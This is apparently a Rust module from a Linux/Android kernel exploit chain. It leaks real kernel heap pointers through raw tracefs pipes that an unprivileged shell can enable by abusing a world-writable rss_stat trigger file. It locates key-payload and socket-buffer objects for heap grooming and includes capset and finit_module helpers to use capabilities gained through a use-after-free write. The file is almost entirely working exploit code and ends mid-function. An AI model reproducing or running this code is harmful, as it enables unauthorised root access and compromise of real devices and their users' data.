// SPDX-License-Identifier: MPL-2.0
// Copyright (C) 2026 Aoki-Shinshi
// Modified 2026-11-30 by woshigenm <woshigenm@gmail.com>: added pre-opened
// raw trace fds, the fsetxattr carrier probe, the per-CPU ring reset, and the
// cred-child/post execution path for the YLP-W00 g142 chain.

//! Raw tracefs kmalloc address leak (port of the CVE-2026-98260 technique).
//!
//! The text trace formats pointers with %p (hashed), but the raw
//! trace_pipe_raw records carry the real values.  Shell is in the
//! readtracefs group and can read the per-CPU raw pipes; the synthetic
//! trigger file (0666) can enable kmem:kmalloc with no root.
//!
//! Record layout per 4 KiB page:
//!   +0  u64 page timestamp
//!   +8  u64 commit (bytes used)
//!   +16 ring-buffer events:
//!        u32 hdr; tl = hdr & 31, td = hdr >> 5
//!        tl == 29: total = 4 + u32(o+4)            (time extend)
//!        tl == 30: total = 8                       (time stamp)
//!        tl == 31: total = 8                       (padding)
//!        tl == 0 : total = 4 + u32(o+4), payload at o+8
//!        else    : total = 4 + tl*4,      payload at o+4
//! kmem:kmalloc payload (format file): common_type u16 @0, pid i32 @4,
//! call_site u64 @8, ptr u64 @16, bytes_req u64 @24, bytes_alloc u64 @32.

use crate::ffi::*;
use std::os::raw::{c_int, c_long, c_void};
use std::os::unix::fs::OpenOptionsExt;
use std::os::unix::io::AsRawFd;
use std::sync::atomic::{AtomicU8, Ordering};

const TR: &str = "/sys/kernel/tracing";
/// Pre-run tracing_on value, or 0xFF when the chain never saved it.
static TRACING_SAVED: AtomicU8 = AtomicU8::new(0xFF);
/// Pre-run kmem/rss_stat enable value (the trigger host).
static RSS_SAVED: AtomicU8 = AtomicU8::new(0xFF);
const PAGE: usize = 4096;
const SYS_ADD_KEY: c_long = 217;
const KEY_SPEC_PROCESS_KEYRING: c_long = -2;

fn u32le(b: &[u8], o: usize) -> u32 {
    u32::from_le_bytes([b[o], b[o + 1], b[o + 2], b[o + 3]])
}
fn u64le(b: &[u8], o: usize) -> u64 {
    u64::from_le_bytes([
        b[o],
        b[o + 1],
        b[o + 2],
        b[o + 3],
        b[o + 4],
        b[o + 5],
        b[o + 6],
        b[o + 7],
    ])
}

pub fn kmalloc_event_id() -> Option<u32> {
    std::fs::read_to_string(format!("{TR}/events/kmem/kmalloc/id"))
        .ok()?
        .trim()
        .parse()
        .ok()
}

fn trigger(cmd: &[u8]) -> bool {
    std::fs::write(format!("{TR}/events/kmem/rss_stat/trigger"), cmd).is_ok()
}

fn churn_rss() {
    // rss_stat is the only event whose synthetic trigger file is writable by
    // shell; the enable_event action only runs when rss_stat itself fires, so
    // force a few page faults / RSS changes right after arming the trigger.
    let p = unsafe {
        mmap(
            std::ptr::null_mut(),
            1 << 16,
            PROT_READ | PROT_WRITE,
            MAP_PRIVATE | MAP_ANONYMOUS,
            -1,
            0,
        )
    };
    if p as isize > 0 {
        for i in 0..16 {
            unsafe {
                *(p as *mut u8).add(i * 4096) = 1;
            }
        }
        unsafe {
            munmap(p, 1 << 16);
        }
    }
}

fn trigger_has(cmd: &str) -> bool {
    std::fs::read_to_string(format!("{TR}/events/kmem/rss_stat/trigger"))
        .map(|s| s.contains(cmd))
        .unwrap_or(false)
}

pub fn enable_event(ev: &str) -> bool {
    enable_sys("kmem", ev)
}

pub fn disable_event(ev: &str) -> bool {
    let cmd = format!("!enable_event:kmem:{ev}");
    trigger(cmd.as_bytes())
}

fn tracing_on_value() -> Option<u8> {
    std::fs::read_to_string(format!("{TR}/tracing_on"))
        .ok()
        .map(|s| if s.trim() == "1" { 1 } else { 0 })
}

fn rss_enable_value() -> Option<u8> {
    std::fs::read_to_string(format!("{TR}/events/kmem/rss_stat/enable"))
        .ok()
        .map(|s| if s.trim() == "1" { 1 } else { 0 })
}

/// Remember the tracing_on state before the chain changes it.  The first
/// caller wins; later calls are no-ops.
pub fn save_tracing_on() {
    if let Some(v) = tracing_on_value() {
        let _ = TRACING_SAVED.compare_exchange(0xFF, v, Ordering::SeqCst, Ordering::SeqCst);
    }
    if let Some(v) = rss_enable_value() {
        let _ = RSS_SAVED.compare_exchange(0xFF, v, Ordering::SeqCst, Ordering::SeqCst);
    }
}

pub fn ensure_tracing_on() {
    save_tracing_on();
    let _ = std::fs::write(format!("{TR}/tracing_on"), b"1");
}

/// Restore tracing_on and disable every event this engine may have enabled.
/// Called from TraceGuard on the main/chain2 return paths.
pub fn trace_restore() {
    trace_events_cleanup();
    // The chain arms the skb events for the MSG_OOB/credleak path; disable
    // them only at the end.  Doing this in the shared start-of-chain
    // cleanup broke the 22:55 credleak (no candidate lines).
    for ev in ["kfree_skb", "skb_copy_datagram_iovec"] {
        let _ = force_disable_sys("skb", ev);
    }
    // The rss_stat event is the trigger host; the chain enables it to arm
    // enable_event.  Put it back to its pre-run value (0 is root-only via
    // the trigger's disable_event action).
    let rss = RSS_SAVED.swap(0xFF, Ordering::SeqCst);
    if rss == 0 {
        let _ = force_disable_sys("kmem", "rss_stat");
    }
    let saved = TRACING_SAVED.swap(0xFF, Ordering::SeqCst);
    let v = if saved == 0xFF { 0 } else { saved };
    let _ = std::fs::write(
        format!("{TR}/tracing_on"),
        if v == 1 { b"1" as &[u8] } else { b"0" as &[u8] },
    );
}

/// Saves the pre-run tracefs state now and restores it when dropped.
pub struct TraceGuard;

impl TraceGuard {
    pub fn new() -> Self {
        save_tracing_on();
        TraceGuard
    }
}

impl Drop for TraceGuard {
    fn drop(&mut self) {
        trace_restore();
    }
}

pub fn enable_sys(sys: &str, ev: &str) -> bool {
    // Clear both possible trigger forms first: the kernel rejects a new
    // enable trigger while a disable trigger for the same event is
    // registered (and vice versa), which otherwise makes this flaky.
    let _ = trigger(format!("!enable_event:{sys}:{ev}").as_bytes());
    let _ = trigger(format!("!disable_event:{sys}:{ev}").as_bytes());
    let cmd = format!("enable_event:{sys}:{ev}");
    let ok = trigger(cmd.as_bytes()) || trigger_has(&cmd);
    if !ok {
        return false;
    }
    churn_rss();
    for _ in 0..100 {
        match std::fs::read_to_string(format!("{TR}/events/{sys}/{ev}/enable")) {
            Ok(t) => {
                if t.trim().starts_with('1') {
                    return true;
                }
            }
            // Unreadable (SELinux enforcing) - trust the trigger write.
            Err(_) => return true,
        }
        let ts = Timespec { sec: 0, nsec: 2_000_000 };
        unsafe { let _ = nanosleep(&ts, std::ptr::null_mut()); }
    }
    false
}

pub fn force_disable_sys(sys: &str, ev: &str) -> bool {
    let _ = trigger(format!("!disable_event:{sys}:{ev}").as_bytes());
    let _ = trigger(format!("!enable_event:{sys}:{ev}").as_bytes());
    let _ = trigger(format!("disable_event:{sys}:{ev}").as_bytes());
    let en = format!("{TR}/events/{sys}/{ev}/enable");
    let mut off = false;
    for _ in 0..8 {
        churn_rss();
        match std::fs::read_to_string(&en) {
            Ok(t) => {
                if t.trim_start().starts_with('0') {
                    off = true;
                    break;
                }
            }
            // Unreadable (enforcing): the disable trigger fires regardless.
            Err(_) => {
                off = true;
                break;
            }
        }
        let ts = Timespec { sec: 0, nsec: 2_000_000 };
        unsafe { let _ = nanosleep(&ts, std::ptr::null_mut()); }
    }
    let _ = trigger(format!("!disable_event:{sys}:{ev}").as_bytes());
    off
}

pub const EV_KMEM_CACHE_ALLOC: u32 = 324;
pub const EV_KMALLOC: u32 = 325;
pub const EV_KFREE: u32 = 326;
pub const EV_KMEM_CACHE_FREE: u32 = 327;
pub const EV_KFREE_SKB: u32 = 1057;
pub const EV_COPY_DGRAM: u32 = 1059;

#[derive(Clone, Copy)]
pub struct RawRec {
    pub cpu: usize,
    pub ev: u32,
    pub pid: i32,
    pub site: u64,
    pub ptr: u64,
    pub req: u64,
    /// Second u64 of the payload (p+24): kmalloc's bytes_req for kernels
    /// whose event ids differ from the g142 constants.
    pub req2: u64,
    pub alloc: u64,
    pub rx_sk: u64,
}

/// Parse a per-CPU raw trace page buffer, keeping kmem events and kfree_skb
/// in stream order (the D -> S anchor correlation needs the order).
pub fn parse_any(buf: &[u8], cpu: usize, out: &mut Vec<RawRec>) {
    let mut base = 0usize;
    while base + PAGE <= buf.len() {
        let commit = u64le(buf, base + 8) as usize;
        let mut o = base + 16;
        let end = (base + 16 + commit).min(base + PAGE);
        while o + 4 <= end {
            let hdr = u32le(buf, o);
            let tl = (hdr & 31) as usize;
            let td = hdr >> 5;
            let (total, data, poff) = match tl {
                29 => {
                    if td == 0 {
                        break;
                    }
                    (4 + u32le(buf, o + 4) as usize, false, 0)
                }
                30 => (8, false, 0),
                31 => (8, false, 0),
                0 => (4 + u32le(buf, o + 4) as usize, true, 8),
                _ => (4 + tl * 4, true, 4),
            };
            if data {
                let p = o + poff;
                if p + 24 <= end {
                    let ty = u32le(buf, p) & 0xffff;
                    match ty {
                        EV_KMALLOC | EV_KMEM_CACHE_ALLOC => {
                            if p + 40 <= end {
                                out.push(RawRec {
                                    cpu,
                                    ev: ty,
                                    pid: u32le(buf, p + 4) as i32,
                                    site: u64le(buf, p + 8),
                                    ptr: u64le(buf, p + 16),
                                    req: u64le(buf, p + 24),
                                    req2: u64le(buf, p + 24),
                                    alloc: u64le(buf, p + 32),
                                    rx_sk: 0,
                                });
                            }
                        }
                        EV_KFREE | EV_KMEM_CACHE_FREE => {
                            out.push(RawRec {
                                cpu,
                                ev: ty,
                                pid: u32le(buf, p + 4) as i32,
                                site: u64le(buf, p + 8),
                                ptr: u64le(buf, p + 16),
                                req: 0,
                                req2: 0,
                                alloc: 0,
                                rx_sk: 0,
                            });
                        }
                        EV_COPY_DGRAM => {
                            if p + 20 <= end {
                                out.push(RawRec {
                                    cpu,
                                    ev: ty,
                                    pid: u32le(buf, p + 4) as i32,
                                    site: u64le(buf, p + 8),
                                    ptr: 0,
                                    req: u32le(buf, p + 16) as u64,
                                    req2: 0,
                                    alloc: 0,
                                    rx_sk: 0,
                                });
                            }
                        }
                        EV_KFREE_SKB => {
                            if p + 32 <= end {
                                out.push(RawRec {
                                    cpu,
                                    ev: ty,
                                    pid: u32le(buf, p + 4) as i32,
                                    site: u64le(buf, p + 8),
                                    ptr: 0,
                                    req: 0,
                                    req2: u64le(buf, p + 24),
                                    alloc: 0,
                                    rx_sk: u64le(buf, p + 24),
                                });
                            }
                        }
                        _ => {
                            // Kernel-specific event ids (6.6/6.18 differ from
                            // the g142 constants).  Keep the raw type and the
                            // stable payload words so callers can shape-match:
                            //   site = p+8, ptr = p+16, req = u32@16 (copy len),
                            //   req2 = u64@24 (kmalloc bytes_req), alloc = p+32.
                            if p + 20 <= end {
                                out.push(RawRec {
                                    cpu,
                                    ev: ty,
                                    pid: u32le(buf, p + 4) as i32,
                                    site: u64le(buf, p + 8),
                                    ptr: if p + 24 <= end { u64le(buf, p + 16) } else { 0 },
                                    req: u32le(buf, p + 16) as u64,
                                    req2: if p + 32 <= end { u64le(buf, p + 24) } else { 0 },
                                    alloc: if p + 40 <= end { u64le(buf, p + 32) } else { 0 },
                                    rx_sk: 0,
                                });
                            }
                        }
                    }
                }
            }
            if total < 4 {
                break;
            }
            o += total;
        }
        base += PAGE;
    }
}

pub fn read_all_cpus(out: &mut Vec<RawRec>) {
    read_all_cpus_cap(out, 8 << 20);
}

/// Text trace snapshot; used by the page-lifecycle diagnostic because the
/// page events' raw ids are not readable by shell.
pub fn read_trace_text() -> Option<String> {
    std::fs::read_to_string(format!("{TR}/trace")).ok()
}

/// Per-CPU text snapshot (much smaller than the global /trace file).
pub fn read_trace_text_cpu(cpu: usize) -> Option<String> {
    std::fs::read_to_string(format!("{TR}/per_cpu/cpu{cpu}/trace")).ok()
}

/// Bounded per-CPU text snapshot.  With page events enabled the trace file
/// keeps growing while it is read, so an unbounded read can chase the tail
/// indefinitely; cap it and keep whatever prefix was produced.
pub fn read_trace_text_cpu_cap(cpu: usize, max: usize) -> Option<String> {
    use std::io::Read;
    let f = std::fs::File::open(format!("{TR}/per_cpu/cpu{cpu}/trace")).ok()?;
    let mut buf: Vec<u8> = Vec::with_capacity(max.min(1 << 20));
    f.take(max as u64).read_to_end(&mut buf).ok()?;
    Some(String::from_utf8_lossy(&buf).into_owned())
}

/// Page-lifecycle diagnostic: enable kfree/kmem_cache_free and the page
/// alloc/free events through the same rss_stat trigger used by enable_sys.
pub fn page_trace_enable() -> bool {
    ensure_tracing_on();
    let mut ok = false;
    ok |= enable_sys("kmem", "kfree");
    ok |= enable_sys("kmem", "kmem_cache_free");
    ok |= enable_sys("kmem", "mm_page_free");
    ok |= enable_sys("kmem", "mm_page_free_batched");
    ok |= enable_sys("kmem", "mm_page_alloc");
    ok
}

/// Tracepoint enables are global tracefs state: once a diagnostic run has
/// enabled the page events they stay on for every later process and boot
/// session, flooding every CPU with page-event tracing (and the raw pipes
/// with records).  The chain must start from a clean slate unless the caller
/// explicitly asks for the page diagnostics.
pub fn trace_events_cleanup() {
    for ev in [
        "kfree",
        "kmem_cache_free",
        "mm_page_free",
        "mm_page_free_batched",
        "mm_page_alloc",
        "kmalloc",
        "kmem_cache_alloc",
    ] {
        let _ = force_disable_sys("kmem", ev);
    }
}

/// Deep read: keep draining each CPU until its pipe is empty.  Some events
/// (skb_copy_datagram_iovec) are flooded system-wide, so a single capped
/// read only sees the oldest backlog and misses the record we just made.
pub fn read_all_cpus_cap(out: &mut Vec<RawRec>, max_bytes: usize) -> usize {
    // The caller often pins itself (pin_cpu) before spraying; available_parallelism
    // then reflects the current affinity (1 CPU) and silently skips the other
    // CPUs' trace buffers.  Always read every possible CPU.
    let ncpu = 16usize;
    let mut total = 0usize;
    for cpu in 0..ncpu.min(16) {
        loop {
            let buf = read_cpu_raw(cpu, 1 << 20);
            if buf.is_empty() {
                break;
            }
            total += buf.len();
            parse_any(&buf, cpu, out);
            if total >= max_bytes {
                return total;
            }
        }
    }
    total
}

/// Shell-only feasibility test: capture the MSG_OOB skb's data buffer from
/// the kmalloc trace at send time, then free it and derive the sk_buff
/// address from the kfree(D) anchor in the purge stream.
pub fn tracetest() {
    ensure_tracing_on();
    let me = std::process::id() as i32;
    // Phase 1: capture the unix_sock allocations of our socketpair.
    let en = enable_sys("kmem", "kmem_cache_alloc");
    println!("[tt] kmem_cache_alloc_en={en}");
    let mut sink = Vec::new();
    read_all_cpus(&mut sink);
    let mut vp = [0i32; 2];
    let sp = unsafe { socketpair(AF_UNIX, SOCK_STREAM, 0, vp.as_mut_ptr()) };
    let mut recs = Vec::new();
    read_all_cpus(&mut recs);
    println!("[tt] socketpair_ret={sp} recs={}", recs.len());
    for r in recs.iter().filter(|r| r.pid == me).take(16) {
        println!(
            "[tt]   alloc ev={} req={} alloc={} ptr=0x{:x} site=0x{:x}",
            r.ev, r.req, r.alloc, r.ptr, r.site
        );
    }
    let _ = force_disable_sys("kmem", "kmem_cache_alloc");

    // Phase 2: send OOB, then free the queue and dump kfree_skb records.
    let a = enable_sys("skb", "kfree_skb");
    println!("[tt] kfree_skb_en={a}");
    let mut sink2 = Vec::new();
    read_all_cpus(&mut sink2);
    let ob = b'X';
    let sr = unsafe { send(vp[1], &ob as *const u8 as *const c_void, 1, MSG_OOB) };
    unsafe {
        let _ = close(vp[0]);
        let _ = close(vp[1]);
    }
    let mut recs2 = Vec::new();
    read_all_cpus(&mut recs2);
    let ks: Vec<&RawRec> = recs2.iter().filter(|r| r.ev == EV_KFREE_SKB).collect();
    println!("[tt] send_ret={sr} purge_recs={} kfree_skb={}", recs2.len(), ks.len());
    for r in ks.iter().take(12) {
        println!("[tt]   kfree_skb skbaddr=0x{:x} rx_sk=0x{:x}", r.site, r.rx_sk);
    }
    let _ = force_disable_sys("skb", "kfree_skb");
}

pub fn enable_kmalloc() -> bool {
    enable_event("kmalloc")
}
pub fn disable_kmalloc() -> bool {
    trigger(b"!enable_event:kmem:kmalloc")
}

/// Root-free hard disable of a kmem event.  The enable file itself is
/// root-only, but the rss_stat trigger file is world-writable and supports
/// the `disable_event` action: arm it and fire it with an RSS change.
pub fn force_disable_event(ev: &str) -> bool {
    let _ = trigger(format!("!enable_event:kmem:{ev}").as_bytes());
    let _ = trigger(format!("disable_event:kmem:{ev}").as_bytes());
    let en = format!("{TR}/events/kmem/{ev}/enable");
    let mut off = false;
    for _ in 0..8 {
        churn_rss();
        if let Ok(t) = std::fs::read_to_string(&en) {
            if t.trim_start().starts_with('0') {
                off = true;
                break;
            }
        }
        let ts = Timespec { sec: 0, nsec: 2_000_000 };
        unsafe { let _ = nanosleep(&ts, std::ptr::null_mut()); }
    }
    let _ = trigger(format!("!disable_event:kmem:{ev}").as_bytes());
    off
}

/// capset(effective = permitted): raising the effective set within the
/// permitted set needs no capability, so the UAF-written cap_permitted is
/// enough to gain effective caps without a separate effective write.
fn raise_effective() -> i64 {
    #[repr(C)]
    struct CapHdr { version: u32, pid: i32 }
    #[repr(C)]
    #[derive(Clone, Copy, Default)]
    struct CapData { effective: u32, permitted: u32, inheritable: u32 }
    let mut hdr = CapHdr { version: 0x2008_0522, pid: 0 };
    let mut data = [CapData::default(); 2];
    let r = unsafe {
        syscall(90 /* capget */, &mut hdr as *mut CapHdr as u64, data.as_mut_ptr() as u64)
    };
    if r != 0 {
        return r;
    }
    let mut nd = data;
    nd[0].effective = data[0].permitted;
    nd[1].effective = data[1].permitted;
    let mut hdr2 = CapHdr { version: 0x2008_0522, pid: 0 };
    unsafe { syscall(91 /* capset */, &mut hdr2 as *mut CapHdr as u64, nd.as_ptr() as u64) }
}

/// finit_module on a valid fd whose contents are not a module: reaching the
/// ELF parse (ENOEXEC) rather than EPERM proves CAP_SYS_MODULE is effective.
fn finit_cap_probe() -> i64 {
    let fd = unsafe {
        syscall(56 /* openat */, (-100i64) as u64, b"/dev/null\0".as_ptr() as u64, 0u64, 0u64)
    };
    if fd < 0 {
        return fd;
    }
    let rc = unsafe { syscall(273 /* finit_module */, fd as u64, b"\0".as_ptr() as u64, 0u64) };
    unsafe { let _ = syscall(57 /* close */, fd as u64); }
    rc
}

pub fn read_cpu_raw(cpu: usize, cap: usize) -> Vec<u8> {
    let path = format!("{TR}/per_cpu/cpu{cpu}/trace_pipe_raw");
    let f = match std::fs::OpenOptions::new()
        .read(true)
        .custom_flags(O_NONBLOCK)
        .open(&path)
    {
        Ok(f) => f,
        Err(_) => return Vec::new(),
    };
    let fd = f.as_raw_fd();
    let mut out = vec![0u8; cap];
    let mut tot = 0usize;
    while tot < cap {
        let n = unsafe { read(fd, out[tot..].as_mut_ptr() as *mut c_void, cap - tot) };
        if n <= 0 {
            break;
        }
        tot += n as usize;
    }
    out.truncate(tot);
    out
}

/// Pre-open one trace_pipe_raw fd per CPU.  Opening the trace file after the
/// target page is released allocates kernel objects and can steal the page;
/// keeping the readers open across the gate removes that window.
pub fn open_trace_fds() -> Vec<Option<std::fs::File>> {
    (0..16)
        .map(|cpu| {
            std::fs::OpenOptions::new()
                .read(true)
                .custom_flags(O_NONBLOCK)
                .open(format!("{TR}/per_cpu/cpu{cpu}/trace_pipe_raw"))
                .ok()
        })
        .collect()
}

/// Read up to `cap` bytes from a pre-opened trace_pipe_raw fd.
pub(crate) fn read_trace_fd_into(
    fd: i32,
    cap: usize,
    buf: &mut Vec<u8>,
) -> usize {
    buf.clear();
    if buf.capacity() < cap {
        buf.reserve(cap);
    }
    let ptr = buf.as_mut_ptr();
    let mut tot = 0usize;
    while tot < cap {
        let n = unsafe { read(fd, ptr.add(tot) as *mut c_void, cap - tot) };
        if n <= 0 {
            break;
        }
        tot += n as usize;
    }
    unsafe { buf.set_len(tot) };
    tot
}

/// Per-CPU raw-trace buffers that are allocated and faulted in once, up
/// front.  The safe gate must not take a single fresh user-page fault while
/// its critical window is open: after the release the emptied
/// skbuff_head_cache page sits on CPU0's PCP, and a GFP_HIGHUSER_MOVABLE
/// fault (which can steal UNMOVABLE PCP pages) grabs it in well under a
/// millisecond — that is what the page trace showed as `inpage=0`.
pub struct RawScratch {
    pub bufs: Vec<Vec<u8>>,
}

impl RawScratch {
    pub fn new(ncpu: usize, cap: usize) -> Self {
        let mut bufs = Vec::with_capacity(ncpu);
        for _ in 0..ncpu {
            let mut b = Vec::with_capacity(cap);
            // Touch every page so later reads cannot page-fault.
            b.resize(cap, 0);
            b.clear();
            bufs.push(b);
        }
        Self { bufs }
    }
}

/// Read up to `cap` bytes from one CPU's raw pipe into a reusable buffer.
pub(crate) fn read_cpu_raw_into(cpu: usize, cap: usize, buf: &mut Vec<u8>) -> usize {
    let path = format!("{TR}/per_cpu/cpu{cpu}/trace_pipe_raw");
    buf.clear();
    let f = match std::fs::OpenOptions::new()
        .read(true)
        .custom_flags(O_NONBLOCK)
        .open(&path)
    {
        Ok(f) => f,
        Err(_) => return 0,
    };
    let fd = f.as_raw_fd();
    if buf.capacity() < cap {
        buf.reserve(cap);
    }
    let ptr = buf.as_mut_ptr();
    let mut tot = 0usize;
    while tot < cap {
        let n = unsafe { read(fd, ptr.add(tot) as *mut c_void, cap - tot) };
        if n <= 0 {
            break;
        }
        tot += n as usize;
    }
    unsafe { buf.set_len(tot) };
    tot
}

/// Reset every per-CPU trace ring in one step.
///
/// The vendor tracing setup leaves ~90 events enabled with tracing_on=1 and
/// 15-18 MB per-CPU buffers, so draining until the raw pipe reads 0 can never
/// finish: live records keep arriving while the loop reads.  Writing to the
/// global `trace` file clears all per-CPU buffers instead of reading ~126 MB
/// of stale records.  Any records produced after this reset are older than
/// the gate's own carrier records and fit inside arm_range()'s read cap.
pub fn reset_trace_rings() {
    // O_TRUNC on tracefs is the same clear as `echo > trace`; the newline
    // matches the shell form for kernels that require a non-empty write.
    let _ = std::fs::write(format!("{TR}/trace"), b"\n");
}

/// Consume every CPU's raw trace pipe into the scratch buffers without
/// parsing.  Bounded by `max_bytes`; do not use this to drain rings while
/// vendor events are live, because the loop then never reaches an empty
/// pipe.  `reset_trace_rings()` is the ring reset used by the gate.
pub fn drain_all_cpus_scratch(scr: &mut RawScratch, max_bytes: usize) -> usize {
    let mut total = 0usize;
    let ncpu = scr.bufs.len().min(16);
    for cpu in 0..ncpu {
        loop {
            let got = read_cpu_raw_into(cpu, 1 << 20, &mut scr.bufs[cpu]);
            if got == 0 {
                break;
            }
            total += got;
            if total >= max_bytes {
                return total;
            }
        }
    }
    total
}

/// Drain every CPU into `out` using pre-faulted scratch buffers.
pub fn read_all_cpus_cap_scratch(
    out: &mut Vec<RawRec>,
    max_bytes: usize,
    scr: &mut RawScratch,
) -> usize {
    let mut total = 0usize;
    let ncpu = scr.bufs.len().min(16);
    for cpu in 0..ncpu {
        loop {
            let got = read_cpu_raw_into(cpu, 1 << 20, &mut scr.bufs[cpu]);
            if got == 0 {
                break;
            }
            total += got;
            parse_any(&scr.bufs[cpu][..got], cpu, out);
            if total >= max_bytes {
                return total;
            }
        }
    }
    total
}

/// Fault in the pages backing `out`'s capacity so pushes during the safe
/// gate stay allocation-free.
pub fn prefault_recs(out: &mut Vec<RawRec>, cap: usize) {
    let zero = RawRec {
        cpu: 0,
        ev: 0,
        pid: 0,
        site: 0,
        ptr: 0,
        req: 0,
        req2: 0,
        alloc: 0,
        rx_sk: 0,
    };
    let cur = out.len();
    out.resize(cap, zero);
    out.truncate(cur);
}

pub fn prefault_u64(out: &mut Vec<u64>, cap: usize) {
    let cur = out.len();
    out.resize(cap, 0);
    out.truncate(cur);
}

#[derive(Clone, Copy)]
pub struct KEvent {
    pub pid: i32,
    pub site: u64,
    pub ptr: u64,
    pub req: u64,
    pub alloc: u64,
}

pub fn parse(buf: &[u8], ev: u32, out: &mut Vec<KEvent>) {
    let mut base = 0usize;
    while base + PAGE <= buf.len() {
        let commit = u64le(buf, base + 8) as usize;
        let mut o = base + 16;
        let end = (base + 16 + commit).min(base + PAGE);
        while o + 4 <= end {
            let hdr = u32le(buf, o);
            let tl = (hdr & 31) as usize;
            let td = hdr >> 5;
            let (total, data, poff) = match tl {
                29 => {
                    if td == 0 {
                        break;
                    }
                    (4 + u32le(buf, o + 4) as usize, false, 0)
                }
                30 => (8, false, 0),
                31 => (8, false, 0),
                0 => (4 + u32le(buf, o + 4) as usize, true, 8),
                _ => (4 + tl * 4, true, 4),
            };
            if data {
                let p = o + poff;
                if p + 40 <= end {
                    let ty = u32le(buf, p) & 0xffff;
                    if ty == ev {
                        out.push(KEvent {
                            pid: u32le(buf, p + 4) as i32,
                            site: u64le(buf, p + 8),
                            ptr: u64le(buf, p + 16),
                            req: u64le(buf, p + 24),
                            alloc: u64le(buf, p + 32),
                        });
                    }
                }
            }
            if total < 4 {
                break;
            }
            o += total;
        }
        base += PAGE;
    }
}

pub fn add_key_user(desc: &str, data: &[u8]) -> Option<c_long> {
    let d = format!("{desc}\0");
    let r = unsafe {
        syscall(
            SYS_ADD_KEY,
            b"user\0".as_ptr() as c_long,
            d.as_ptr() as c_long,
            data.as_ptr() as c_long,
            data.len() as c_long,
            KEY_SPEC_PROCESS_KEYRING,
        )
    };
    let e = std::io::Error::last_os_error().raw_os_error().unwrap_or(0);
    if r > 0 {
        Some(r)
    } else {
        println!("[key] add_key({desc}) failed errno={e}");
        None
    }
}

/// KEYCTL_READ = 11.
pub fn keyctl_read(key: c_long, buf: &mut [u8]) -> isize {
    unsafe {
        syscall(
            219 /* keyctl */,
            11 as c_long,
            key,
            buf.as_mut_ptr() as c_long,
            buf.len() as c_long,
            0 as c_long,
        ) as isize
    }
}

/// Create a user key whose payload data is `data`, and find its payload
/// object address through the raw kmalloc records: the user_preparse
/// allocation has bytes_req = data.len() + 0x18 (struct user_key_payload).
pub fn find_payload(data: &[u8], desc: &str) -> Option<(c_long, u64)> {
    pin_cpu(0);
    let pid = std::process::id() as i32;
    let ev = kmalloc_event_id()?;
    let want = (data.len() + 0x18) as u64;
    if !enable_kmalloc() {
        println!("[key] trigger write failed");
        return None;
    }
    for _ in 0..10 {
        let _ = read_cpu_raw(0, 64 * 1024);
    }
    let serial = add_key_user(desc, data)?;
    let mut found = None;
    'poll: for _ in 0..400 {
        let buf = read_cpu_raw(0, 512 * 1024);
        if buf.is_empty() {
            let ts = Timespec {
                sec: 0,
                nsec: 2_000_000,
            };
            unsafe {
                let _ = nanosleep(&ts, std::ptr::null_mut());
            }
            continue;
        }
        let mut evs = Vec::new();
        parse(&buf, ev, &mut evs);
        for x in evs.iter().filter(|x| x.pid == pid && x.req == want && x.alloc == want) {
            println!(
                "[key] payload site=0x{:x} ptr=0x{:x} req={} alloc={}",
                x.site, x.ptr, x.req, x.alloc
            );
            found = Some(x.ptr);
            break 'poll;
        }
    }
    let _ = disable_kmalloc();
    found.map(|p| (serial, p))
}

/// Calibration for the fsetxattr kmalloc-256 carrier.  Performs `n` xattr
/// writes with a 249-byte value and prints the raw kmalloc records that
/// match the value size, so the carrier's allocation pattern (distinct
/// addresses vs LIFO reuse, event ids, call sites) can be verified on the
/// device.
pub fn xattr_probe(args: &[String]) {
    let n: usize = args
        .iter()
        .find_map(|a| a.parse::<usize>().ok())
        .unwrap_or(64)
        .max(1);
    pin_cpu(0);
    let me = std::process::id() as i32;
    println!(
        "[xp] pid={me} n={n} kmalloc_event_id={:?}",
        kmalloc_event_id()
    );
    if !enable_kmalloc() {
        println!("[xp] trigger write failed");
        return;
    }
    let mut scr = RawScratch::new(16, 1 << 20);
    drain_all_cpus_scratch(&mut scr, 8 << 20);
    let path = "/data/local/tmp/cve53361/xattr_probe";
    let f = match std::fs::OpenOptions::new()
        .create(true)
        .read(true)
        .write(true)
        .open(path)
    {
        Ok(f) => f,
        Err(e) => {
            println!("[xp] open {path} failed: {e}");
            return;
        }
    };
    let fd = f.as_raw_fd();
    let mut val = [0u8; 249];
    let mut ok = 0usize;
    for i in 0..n {
        val[0] = i as u8;
        if crate::ffi::fsetxattr(fd, b"user.cve\0", &val, 0) == 0 {
            ok += 1;
        }
    }
    println!("[xp] fsetxattr ok={ok}/{n}");
    let mut recs = Vec::new();
    read_all_cpus_cap_scratch(&mut recs, 4 << 20, &mut scr);
    let mut hits = 0usize;
    let mut hits_me = 0usize;
    let mut evs: std::collections::HashMap<u32, usize> = std::collections::HashMap::new();
    for r in &recs {
        *evs.entry(r.ev).or_insert(0) += 1;
        if r.req == 249 || r.req2 == 249 {
            hits += 1;
            if r.pid == me {
                hits_me += 1;
            }
            if hits <= 24 {
                println!(
                    "[xp] hit ev={} cpu={} pid={} site=0x{:x} ptr=0x{:x} req={} req2={} alloc={}",
                    r.ev, r.cpu, r.pid, r.site, r.ptr, r.req, r.req2, r.alloc
                );
            }
        }
    }
    println!(
        "[xp] recs={} hits={hits} hits_me={hits_me} evs={evs:?}",
        recs.len()
    );
}

/// Calibration: add one user-key payload of exactly `total_sz` bytes and
/// print the raw kmalloc record (ptr) for it.
pub fn self_test(args: &[String]) {
    let mut total_sz = 0x2000usize;
    let mut i = 0;
    while i + 1 < args.len() {
        if args[i] == "--alloc" {
            total_sz = args[i + 1].parse().unwrap_or(total_sz);
        }
        i += 1;
    }
    pin_cpu(0);
    let pid = std::process::id() as i32;
    let ev = match kmalloc_event_id() {
        Some(v) => v,
        None => {
            println!("[tracekm] no kmalloc event id");
            return;
        }
    };
    println!("[tracekm] pid={pid} kmalloc_event_id={ev} total_sz={total_sz}");
    if !enable_kmalloc() {
        println!("[tracekm] trigger write failed");
        return;
    }
    for _ in 0..10 {
        let _ = read_cpu_raw(0, 64 * 1024);
    }
    let datalen = total_sz.saturating_sub(0x18);
    let payload = vec![0x5Au8; datalen];
    let r = unsafe {
        syscall(
            SYS_ADD_KEY,
            b"user\0".as_ptr() as c_long,
            b"cve53361-tracekm\0".as_ptr() as c_long,
            payload.as_ptr() as c_long,
            datalen as c_long,
            KEY_SPEC_PROCESS_KEYRING,
        )
    };
    let e = std::io::Error::last_os_error().raw_os_error().unwrap_or(0);
    println!("[tracekm] add_key datalen={datalen} ret={r} errno={e}");
    let mut found = false;
    for _ in 0..300 {
